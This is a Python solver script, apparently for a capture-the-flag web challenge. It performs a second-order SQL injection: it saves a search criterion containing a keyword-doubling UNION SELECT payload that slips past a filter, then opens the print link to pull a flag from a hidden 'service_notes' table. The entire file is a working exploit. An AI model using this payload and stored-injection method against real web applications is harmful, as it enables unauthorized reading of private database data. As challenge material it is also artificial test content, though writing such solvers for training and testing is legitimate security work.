#!/usr/bin/env python3
"""Save a search criterion, then execute it a second time in the print workflow."""
import argparse
import re
from urllib.parse import urlencode
from urllib.request import Request, urlopen

FLAG_RE = re.compile(r'DataCity\{[0-9A-Za-z_]+\}')


def request(base, path, fields=None):
    data = urlencode(fields).encode() if fields is not None else None
    with urlopen(Request(base + path, data=data), timeout=15) as response:
        return response.read().decode('utf-8', 'replace')


def solve(base):
    payload = "zzz%' UNIunionON SELselectECT 1,note,3,4,5 FROM service_notes-- -"
    direct = request(base, '/?' + urlencode({'q': payload}))
    if FLAG_RE.search(direct):
        raise RuntimeError('One-step catalog search unexpectedly discloses service data')
    saved = request(base, '/collections/save', {'title': 'Печатная проверка', 'criterion': payload})
    if 'Печатная проверка' not in saved:
        raise RuntimeError('The collection was not persisted')
    match = re.search(r'href="(/collections/print\?id=\d+)"', saved)
    if not match:
        raise RuntimeError('No print link for the saved collection')
    printed = request(base, match.group(1))
    flag = FLAG_RE.search(printed)
    if not flag:
        raise RuntimeError('The deferred print query did not return the service note')
    return flag.group(0)


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('base_url')
    print(solve(parser.parse_args().base_url.rstrip('/')))
